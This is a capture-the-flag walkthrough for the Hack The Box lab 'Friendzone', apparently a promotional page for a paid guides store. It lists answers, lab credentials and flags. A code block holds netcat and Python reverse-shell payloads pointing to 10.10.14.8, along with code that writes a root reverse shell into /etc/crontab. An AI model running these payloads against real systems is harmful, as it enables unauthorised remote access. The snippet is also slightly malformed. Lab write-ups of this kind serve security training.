# ⚡ SecLabs Playbook: Friendzone

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Friendzone** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Friendzone` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** What is the common name for the box given on the TLS certificate on one of the open ports?

* **Observed Evidence / Output:** friendzone.red

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the name of the Samba share that allows for anonymous read and write access?

* **Observed Evidence / Output:** Development

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** What is the admin password available from `creds.txt` in one of the SMB shares?

* **Observed Evidence / Output:** WORKWORKHhallelujah@#

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

There are several subdomains of the friendzone.red domain available on this server. What is the name of the subdomain that returns a login form with the title "Login Form for FriendZone"?

* **Observed Evidence / Output:** administrator1.friendzone.red

![step_05.png](./images/step_05.png)

**The** `dashboard.php` **page seems to be including another page that provides a timestamp. That page can also be visited directly. What is the relative path on the webserver to that page?**

* **Observed Evidence / Output:** /timestamp.php

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What's the full path on FriendZone to the directory that is shared by Samba as the Development share?

* **Observed Evidence / Output:** /etc/Development

![step_07.png](./images/step_07.png)

> **Assessment Query / Target Milestone:** What user is the webserver running as?

* **Observed Evidence / Output:** www-data

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

**Submit the flag located in the friend user's home directory.**

* **Observed Evidence / Output:** 98481de2d4551e6d419ce1c425c96106

![step_11.png](./images/step_11.png)

> **Assessment Query / Target Milestone:** What is the friend user's password?

* **Observed Evidence / Output:** Agpyu12!0.213$

![step_12.png](./images/step_12.png)

> **Assessment Query / Target Milestone:** What is the full path to the script that root is running every few minutes on a cron?

* **Observed Evidence / Output:** /opt/server_admin/reporter.py

![step_13.png](./images/step_13.png)

![step_14.png](./images/step_14.png)

> **Assessment Query / Target Milestone:** What is the full path to the file related to `reporter.py` that is also world-writable?

* **Observed Evidence / Output:** /usr/lib/python2.7/os.py

![step_15.png](./images/step_15.png)

**Submit the flag located in root's home directory.**

* **Observed Evidence / Output:** 6fb1987d88c0eac063d15ff60bf48f3c

![step_16.png](./images/step_16.png)

```jsx
import os
os.system("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.10.14.8 999 >/tmp/f")

import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.10.14.8",9001))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
import pty
pty.spawn("/bin/bash")'

shell = '''
* * * * * root rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc
10.10.14.8 4444 >/tmp/f
'''
f = open('/etc/crontab', 'a')
f.write(shell)
f.close()
```

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
